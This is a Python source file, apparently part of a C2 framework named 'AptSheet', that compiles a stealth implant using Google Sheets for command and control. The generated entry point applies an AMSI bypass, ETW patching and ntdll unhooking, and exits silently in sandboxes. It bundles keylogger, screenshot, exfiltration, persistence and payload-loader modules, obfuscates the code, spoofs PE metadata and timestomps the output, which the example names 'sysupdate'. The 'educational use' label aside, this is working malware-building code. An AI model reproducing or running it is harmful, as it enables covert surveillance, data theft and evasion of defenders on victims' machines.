"""
Agent compiler using PyInstaller
Creates standalone executables for Windows, Linux, macOS

EDUCATIONAL USE ONLY
"""
import os
import sys
import subprocess
import shutil
import hashlib
import json
from pathlib import Path
from datetime import datetime
# Setup project imports
from common import import_helper

try:
    import PyInstaller.__main__
    PYINSTALLER_AVAILABLE = True
except ImportError:
    PYINSTALLER_AVAILABLE = False
    print("[!] PyInstaller not installed: pip install pyinstaller")

from builder.obfuscator import obfuscate_agent_code
from builder.metadata_spoofing import MetadataSpoofing, Timestomping


class AgentBuilder:
    """Builds standalone agent executables"""

    def __init__(self, config: dict = None):
        """
        Initialize builder

        config = {
            'master_sheet_id': '...',
            'credentials': '...',  # Base64 encoded credentials
            'obfuscation_level': 2,  # 1-3
            'add_upx': True,  # UPX compression
            'icon': 'path/to/icon.ico',  # Optional
            'name': 'agent',  # Output name
        }
        """
        self.config = config or {}
        self.build_dir = Path('build_output')
        self.build_dir.mkdir(exist_ok=True)

        if not PYINSTALLER_AVAILABLE:
            raise ImportError("PyInstaller required: pip install pyinstaller")

    def prepare_agent_code(self, template: str = 'standard') -> Path:
        """
        Prepare agent entry point for PyInstaller.

        Generates a valid Python file that patches sys.modules BEFORE any agent
        module is imported, then calls agent.main(). This ensures the embedded
        config is used instead of common/config.py at runtime.
        """
        print(f"[*] Preparing agent entry point (template: {template})")

        obfuscation_level = self.config.get('obfuscation_level', 2)
        entry_source = self._generate_entry_point()

        # Apply import-safe obfuscation (junk code, decoy imports — no exec wrapping)
        if obfuscation_level >= 2:
            from builder.obfuscator import AdvancedObfuscator
            obfuscator = AdvancedObfuscator()
            entry_source = obfuscator.add_junk_code(entry_source)

        if obfuscation_level >= 3:
            from builder.obfuscator import PyInstallerObfuscator
            decoys = PyInstallerObfuscator.generate_decoy_imports()
            entry_source = decoys + '\n' + entry_source

        entry_path = self.build_dir / 'agent_entry.py'
        with open(entry_path, 'w') as f:
            f.write(entry_source)

        print(f"[+] Entry point prepared: {entry_path}")
        print(f"[+] Obfuscation level: {obfuscation_level}")
        return entry_path

    def _generate_entry_point(self) -> str:
        """
        Generate the stealth PyInstaller entry point.

        Boot order:
          1. Patch sys.modules for common.config + common.import_helper
          2. Windows: AMSI bypass + ETW patch + ntdll unhook
          3. Sandbox/VM/debugger check — sys.exit(0) silently if detected
          4. Suppress stdout/stderr (stealth mode)
          5. Resolve credentials path, launch main()
        """
        master_sheet_id = self.config.get('master_sheet_id', '')
        creds_b64       = self.config.get('credentials', '')
        stealth         = self.config.get('stealth_mode', False)

        if creds_b64:
            creds_code = f"""
import base64 as _b64, tempfile as _tmp, atexit as _atexit, os as _os
_cdata = _b64.b64decode({repr(creds_b64)})
_ctmp  = _tmp.NamedTemporaryFile(delete=False, suffix='.json', mode='wb')
_ctmp.write(_cdata); _ctmp.close()
_atexit.register(lambda: _os.unlink(_ctmp.name))
_agent_creds_path = _ctmp.name
"""
        else:
            creds_code = """
import os as _os, sys as _sys
_exe_dir          = _os.path.dirname(_os.path.abspath(_sys.argv[0]))
_agent_creds_path = _os.path.join(_exe_dir, 'agent_service_account.json')
"""

        suppress_io = (
            "import os as _os2\n"
            "_nul = open(_os2.devnull, 'w')\n"
            "sys.stdout = sys.stderr = _nul\n"
        ) if stealth else ""

        return f'''import sys, os
from types import ModuleType

# ── 1. Patch common.config before any agent module imports it ─────────────
_cfg = ModuleType('common.config')
_cfg.MASTER_SHEET_ID        = {repr(master_sheet_id)}
_cfg.C2_CREDENTIALS         = None
_cfg.DELEGATED_USER_EMAIL   = None
_cfg.SCOPES                 = [
    'https://www.googleapis.com/auth/spreadsheets',
    'https://www.googleapis.com/auth/drive',
]
_cfg.MASTER_COLUMNS     = ['Agent_ID', 'SA_Email', 'Sheet_ID', 'Hostname', 'OS',
                            'First_Seen', 'Last_Beacon', 'Status']
_cfg.AGENT_TABS         = {{'EXFIL': 'Exfiltration', 'TASKS': 'Tasks', 'HEARTBEAT': 'Heartbeat'}}
_cfg.EXFIL_COLUMNS      = ['Timestamp', 'Session_ID', 'Chunk_Index', 'Total_Chunks', 'Payload', 'Type']
_cfg.TASK_COLUMNS       = ['Task_ID', 'Command', 'Args', 'Status', 'Created', 'Updated', 'Result']
_cfg.HEARTBEAT_COLUMNS  = ['Timestamp', 'Status', 'CPU_Percent', 'Memory_Percent', 'Network_Active']
_cfg.JITTER_MIN             = {self.config.get('jitter_min', 3.0)}
_cfg.JITTER_MAX             = {self.config.get('jitter_max', 7.0)}
_cfg.TASK_POLL_INTERVAL     = {self.config.get('poll_interval', 30)}
_cfg.HEARTBEAT_INTERVAL     = {self.config.get('heartbeat_interval', 60)}
_cfg.CHUNK_SIZE             = {self.config.get('chunk_size', 5000)}
_cfg.AGENT_STATE_FILE       = '.aptsheet_state'
_cfg.MASTER_POLL_INTERVAL   = 60
_cfg.AGENT_MONITOR_INTERVAL = 45
_cfg.RECONSTRUCTED_DIR      = 'reconstructed'
_cfg.LOG_FILE               = 'c2_server.log'
_cfg.LOG_LEVEL              = 'INFO'
_cfg.DATA_TYPES             = {{'FILE_CHUNK': 'file_chunk', 'SCREENSHOT': 'screenshot',
                                'KEYLOG': 'keylog', 'COMMAND_OUTPUT': 'cmd_output'}}
_cfg.TASK_STATUS            = {{'PENDING': 'pending', 'RUNNING': 'running',
                                'COMPLETED': 'completed', 'FAILED': 'failed'}}
_cfg.AGENT_STATUS           = {{'ACTIVE': 'active', 'DORMANT': 'dormant',
                                'COMPROMISED': 'compromised', 'OFFLINE': 'offline'}}
_cfg.API_READ_QUOTA         = 100
_cfg.API_WRITE_QUOTA        = 100
_cfg.MAX_RETRIES            = 3
_cfg.RETRY_DELAY            = 10
_cfg.save_master_sheet_id   = lambda sid, email=None: None
_cfg.get_agent_sa_email     = lambda: None
sys.modules['common.config'] = _cfg

_ih = ModuleType('common.import_helper')
_ih.setup_project_path = lambda: None
sys.modules['common.import_helper'] = _ih

# ── 2. Credentials path ───────────────────────────────────────────────────
{creds_code}
_cfg.AGENT_CREDENTIALS = _agent_creds_path

# ── 3. Windows evasion: AMSI bypass, ETW patch, ntdll unhook ─────────────
if sys.platform == 'win32':
    try:
        from agent.obfuscation import WindowsEvasion
        WindowsEvasion.apply_all()
    except Exception:
        pass

# ── 4. Sandbox / VM / debugger check — exit silently if detected ──────────
try:
    from agent.obfuscation import AntiAnalysis
    _ok, _reason = AntiAnalysis.should_execute(threshold=40)
    if not _ok:
        sys.exit(0)
except Exception:
    pass

# ── 5. Suppress console output in stealth mode ───────────────────────────
{suppress_io}

# ── 6. Run agent ─────────────────────────────────────────────────────────
from agent.agent import main
main()
'''

    def build(self, platform: str = 'current', arch: str = 'x64') -> dict:
        """
        Build agent for target platform

        Args:
            platform: 'windows', 'linux', 'macos', or 'current'
            arch: 'x64' or 'x86'

        Returns:
            dict with build info
        """
        platform_map = {'win32': 'windows', 'linux': 'linux', 'darwin': 'darwin'}
        current_platform = platform_map.get(sys.platform, sys.platform)

        if platform == 'current':
            platform = current_platform

        if platform != current_platform:
            # Linux → Windows cross-compilation via Wine
            if current_platform == 'linux' and platform == 'windows':
                print(f"\n{'='*60}")
                print(f"Cross-compiling Windows .exe via Wine")
                print(f"{'='*60}\n")
                agent_code_path = self.prepare_agent_code()
                build_name = self.config.get('name', 'agent')
                timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
                output_name = f"{build_name}_{platform}_{arch}_{timestamp}"
                result = self._build_windows_via_wine(agent_code_path, output_name)
                if result.get('success'):
                    self._post_build_processing(Path(result['output_file']), 'windows')
                    with open(self.build_dir / 'dist' / f"{output_name}.json", 'w') as f:
                        json.dump(result, f, indent=2)
                    print(f"\n{'='*60}")
                    print(f"✅ BUILD SUCCESSFUL (via Wine)")
                    print(f"{'='*60}")
                    print(f"Output: {result['output_file']}")
                    print(f"Size: {result.get('size_mb', 0):.2f} MB")
                return result
            else:
                raise RuntimeError(
                    f"Cannot cross-compile for '{platform}' on '{current_platform}'. "
                    f"Wine-based cross-compilation is only supported: Linux → Windows. "
                    f"Run this command on a {platform} machine for other targets."
                )

        print(f"\n{'='*60}")
        print(f"Building Agent for {platform} ({arch})")
        print(f"{'='*60}\n")

        # Prepare code
        agent_code_path = self.prepare_agent_code()

        # Build output name
        build_name = self.config.get('name', 'agent')
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        output_name = f"{build_name}_{platform}_{arch}_{timestamp}"

        is_windows_target = platform in ('windows', 'win32')

        # PyInstaller options
        pyinstaller_args = [
            str(agent_code_path),
            '--onefile',
            f'--name={output_name}',
            f'--distpath={self.build_dir / "dist"}',
            f'--workpath={self.build_dir / "work"}',
            f'--specpath={self.build_dir / "spec"}',
            '--clean',
        ]

        # No console window on Windows stealth builds; keep console elsewhere
        if is_windows_target and self.config.get('stealth_mode', False):
            pyinstaller_args.append('--noconsole')

        # Windows PE version info (applied at build time — no rcedit needed)
        metadata_template = self.config.get('metadata_template', 'none')
        if is_windows_target and metadata_template and metadata_template != 'none':
            from builder.metadata_spoofing import MetadataSpoofing
            spoofer = MetadataSpoofing()
            version_file = spoofer.generate_version_file(metadata_template, self.build_dir)
            if version_file:
                pyinstaller_args.append(f'--version-file={version_file}')
                print(f"[+] Windows version info: {metadata_template}")

        # Add icon if provided (Windows only)
        if self.config.get('icon') and is_windows_target:
            pyinstaller_args.append(f'--icon={self.config["icon"]}')

        # Add hidden imports
        hidden_imports = [
            'gspread',
            'google.auth',
            'googleapiclient',
            'cryptography',
            'PIL',
            'pynput',
            # Agent modules (ensure they're included)
            'agent.registration',
            'agent.exfiltration',
            'agent.tasking',
            'agent.payload_loader',
            'agent.lolbins',
            'agent.obfuscation',
            'agent.persistence',
            'agent.self_update',
            'agent.modules.screenshot',
            'agent.modules.keylogger',
            # Common modules (common.config is patched at runtime via sys.modules)
            'common.utils',
            'common.crypto',
            'common.sheet_manager',
        ]
        for module in hidden_imports:
            pyinstaller_args.append(f'--hidden-import={module}')

        # UPX compression (smaller binaries)
        if self.config.get('add_upx', True) and shutil.which('upx'):
            pyinstaller_args.append('--upx-dir=upx')
        else:
            pyinstaller_args.append('--noupx')

        pyinstaller_args.append('--noconfirm')

        # Run PyInstaller
        print("[*] Running PyInstaller...")
        print(f"    Command: {' '.join(pyinstaller_args)}\n")

        try:
            PyInstaller.__main__.run(pyinstaller_args)
        except Exception as e:
            print(f"[!] Build failed: {e}")
            return {'success': False, 'error': str(e)}

        # Get output file
        output_dir = self.build_dir / "dist"
        exe_extension = '.exe' if platform in ('windows', 'win32') else ''
        output_file = output_dir / f"{output_name}{exe_extension}"

        if not output_file.exists():
            return {'success': False, 'error': 'Output file not found'}

        # Calculate hash
        with open(output_file, 'rb') as f:
            file_hash = hashlib.sha256(f.read()).hexdigest()

        # Get file size
        file_size = output_file.stat().st_size

        build_info = {
            'success': True,
            'output_file': str(output_file),
            'platform': platform,
            'arch': arch,
            'size': file_size,
            'size_mb': file_size / (1024 * 1024),
            'sha256': file_hash,
            'build_time': datetime.now().isoformat(),
            'config': self.config,
        }

        # Save build metadata
        metadata_file = output_dir / f"{output_name}.json"
        with open(metadata_file, 'w') as f:
            json.dump(build_info, f, indent=2)

        # Post-build processing
        self._post_build_processing(output_file, platform)

        print(f"\n{'='*60}")
        print(f"✅ BUILD SUCCESSFUL")
        print(f"{'='*60}")
        print(f"Output: {output_file}")
        print(f"Size: {build_info['size_mb']:.2f} MB")
        print(f"SHA256: {file_hash[:16]}...")
        print(f"Metadata: {metadata_file}")
        print(f"{'='*60}\n")

        return build_info

    def _post_build_processing(self, output_file: Path, platform: str):
        """Apply post-build stealth techniques"""
        try:
            # Timestomping (cross-platform, no external tools required)
            if self.config.get('timestomp', True):
                print(f"[*] Applying timestomping...")
                if platform in ('windows', 'win32'):
                    Timestomping.match_windows_install(str(output_file))
                else:
                    Timestomping.stomp_old(str(output_file), days_old=365)

        except Exception as e:
            print(f"[!] Post-build processing warning: {e}")
            print(f"[*] Binary is still usable")

    def build_all_platforms(self) -> list:
        """
        Build for all platforms.

        PyInstaller cannot cross-compile: it only produces a binary for the OS
        it is currently running on. This method builds for the current platform
        and reports the others as skipped with an explanation.
        """
        platform_map = {'win32': 'windows', 'linux': 'linux', 'darwin': 'darwin'}
        current = platform_map.get(sys.platform, sys.platform)
        results = []

        for target in ['windows', 'linux', 'darwin']:
            if target == current:
                print(f"\n🔨 Building for {target}...")
                results.append(self.build(platform=target))
            elif current == 'linux' and target == 'windows':
                # Wine cross-compilation: Linux can produce Windows .exe
                print(f"\n🍷 Building for {target} via Wine...")
                results.append(self.build(platform=target))
            else:
                msg = (
                    f"Cross-compilation not supported for this host/target combination. "
                    f"Run on a {target} machine to produce a {target} binary."
                )
                print(f"\n[!] Skipping {target}: {msg}")
                results.append({'success': False, 'platform': target, 'error': msg})

        return results

    # ── Wine cross-compilation (Linux → Windows) ──────────────────────────

    def _find_wine_python(self) -> str:
        """
        Locate the Python.exe installed inside the Wine prefix.

        Searches common installation paths. Returns the first match, or None.
        Run setup_wine_builder.sh once to install Python + deps into Wine.
        """
        import glob
        wine_prefix = os.environ.get('WINEPREFIX', os.path.expanduser('~/.wine'))
        patterns = [
            f"{wine_prefix}/drive_c/Python3*/python.exe",
            f"{wine_prefix}/drive_c/Python*/python.exe",
            f"{wine_prefix}/drive_c/users/*/AppData/Local/Programs/Python/Python*/python.exe",
            f"{wine_prefix}/drive_c/Program Files/Python*/python.exe",
        ]
        for pat in patterns:
            hits = sorted(glob.glob(pat))  # sort so newer Python versions come last
            if hits:
                return hits[-1]
        return None

    def _build_windows_via_wine(self, agent_code_path: Path, output_name: str) -> dict:
        """
        Produce a Windows .exe from a Linux host using Wine.

        Prerequisites (one-time):
            sudo apt install wine64
            ./setup_wine_builder.sh

        Wine runs the Windows Python interpreter, which runs PyInstaller, which
        produces a native Windows PE binary — no emulation at runtime.
        """
        if not shutil.which('wine'):
            return {
                'success': False,
                'error': (
                    "Wine is not installed.\n"
                    "  sudo apt install wine64\n"
                    "  ./setup_wine_builder.sh   (installs Windows Python + deps in Wine)"
                )
            }

        wine_python = self._find_wine_python()
        if not wine_python:
            return {
                'success': False,
                'error': (
                    "Python not found in Wine prefix. Run:\n"
                    "  ./setup_wine_builder.sh\n"
                    "Or manually: wine python-3.11.x-amd64.exe /quiet"
                )
            }

        print(f"[+] Wine Python: {wine_python}")

        # Convert absolute Linux paths to Wine Z: drive paths (Z:\ maps to /)
        def to_wine_path(p: Path) -> str:
            return 'Z:' + str(p.absolute()).replace('/', '\\')

        pyinstaller_args = [
            'wine', wine_python,
            '-m', 'PyInstaller',
            to_wine_path(agent_code_path),
            '--onefile',
            f'--name={output_name}',
            f'--distpath={to_wine_path(self.build_dir / "dist")}',
            f'--workpath={to_wine_path(self.build_dir / "work")}',
            f'--specpath={to_wine_path(self.build_dir / "spec")}',
            '--clean',
            '--noconfirm',
        ]

        # Stealth: no console window
        if self.config.get('stealth_mode', False):
            pyinstaller_args.append('--noconsole')

        # Windows version info (baked into PE at compile time)
        metadata_template = self.config.get('metadata_template', 'none')
        if metadata_template and metadata_template != 'none':
            from builder.metadata_spoofing import MetadataSpoofing
            spoofer = MetadataSpoofing()
            vf = spoofer.generate_version_file(metadata_template, self.build_dir)
            if vf:
                pyinstaller_args.append(f'--version-file={to_wine_path(Path(vf))}')
                print(f"[+] Windows version info: {metadata_template}")

        # Icon
        if self.config.get('icon'):
            pyinstaller_args.append(f'--icon={to_wine_path(Path(self.config["icon"]))}')

        # Hidden imports (same as native build)
        for module in [
            'gspread', 'google.auth', 'googleapiclient', 'cryptography',
            'PIL', 'pynput',
            'agent.registration', 'agent.exfiltration', 'agent.tasking',
            'agent.payload_loader', 'agent.lolbins', 'agent.obfuscation',
            'agent.persistence', 'agent.self_update',
            'agent.modules.screenshot', 'agent.modules.keylogger',
            'common.utils', 'common.crypto', 'common.sheet_manager',
        ]:
            pyinstaller_args.extend(['--hidden-import', module])

        env = os.environ.copy()
        env['WINEDEBUG'] = '-all'   # suppress Wine debug noise

        print("[*] Running PyInstaller inside Wine...")
        print(f"    wine python.exe -m PyInstaller {output_name} ...\n")

        try:
            result = subprocess.run(pyinstaller_args, env=env)
        except Exception as e:
            return {'success': False, 'error': str(e)}

        if result.returncode != 0:
            return {
                'success': False,
                'error': (
                    f"Wine PyInstaller exited with code {result.returncode}.\n"
                    "Check that all Python packages are installed in Wine:\n"
                    "  ./setup_wine_builder.sh"
                )
            }

        output_file = self.build_dir / 'dist' / f'{output_name}.exe'
        if not output_file.exists():
            # PyInstaller sometimes drops the .exe in a subdirectory
            candidates = list((self.build_dir / 'dist').glob(f'{output_name}*'))
            exes = [p for p in candidates if p.suffix == '.exe']
            if not exes:
                return {'success': False, 'error': 'Output .exe not found after build'}
            output_file = exes[0]

        with open(output_file, 'rb') as f:
            file_hash = hashlib.sha256(f.read()).hexdigest()
        file_size = output_file.stat().st_size

        return {
            'success': True,
            'output_file': str(output_file),
            'platform': 'windows',
            'arch': 'x64',
            'size': file_size,
            'size_mb': file_size / (1024 * 1024),
            'sha256': file_hash,
            'build_time': datetime.now().isoformat(),
            'config': self.config,
        }

    def cleanup(self):
        """Clean up build artifacts"""
        if self.build_dir.exists():
            shutil.rmtree(self.build_dir)
        print("[+] Build artifacts cleaned")


class StealthyBuilder(AgentBuilder):
    """Builder optimized for maximum stealth"""

    def __init__(self, config: dict = None):
        super().__init__(config)

        # Override config for maximum stealth
        self.config.update({
            'obfuscation_level': 3,
            'add_upx': True,
            'stealth_mode': True,
        })

    def add_anti_analysis(self, code: str) -> str:
        """Add anti-analysis techniques"""
        return RUNTIME_CHECKS + '\n' + code

    def prepare_agent_code(self, template: str = 'stealthy') -> Path:
        """Prepare maximally obfuscated agent with anti-analysis checks"""
        base_path = super().prepare_agent_code(template)

        # Prepend anti-analysis runtime checks to the entry point
        with open(base_path, 'r') as f:
            code = f.read()

        stealthy_code = self.add_anti_analysis(code)

        stealthy_path = self.build_dir / 'agent_stealthy.py'
        with open(stealthy_path, 'w') as f:
            f.write(stealthy_code)

        return stealthy_path


# Example usage
if __name__ == '__main__':
    print("=== AptSheet Agent Builder ===\n")

    if not PYINSTALLER_AVAILABLE:
        print("[!] Please install: pip install pyinstaller")
        sys.exit(1)

    # Example configuration
    config = {
        'master_sheet_id': '1hI8dd_Mkn0d90uzi0cP_ih3D7IbrbK5P8cDNoxKfZ4U',
        'obfuscation_level': 2,
        'name': 'sysupdate',  # Disguised name
        'add_upx': True,
    }

    # Create builder
    builder = AgentBuilder(config)

    print("[*] This will build the agent for the current platform")
    print("[*] For cross-platform builds, see the build CLI\n")

    # Build for current platform
    result = builder.build()

    if result['success']:
        print("\n[+] Build completed successfully!")
        print(f"[+] Binary location: {result['output_file']}")
        print(f"[+] Size: {result['size_mb']:.2f} MB")
        print(f"[+] SHA256: {result['sha256'][:32]}...")
    else:
        print(f"\n[!] Build failed: {result.get('error')}")

    print("\n[*] For production builds, use:")
    print("    python builder/build_cli.py")
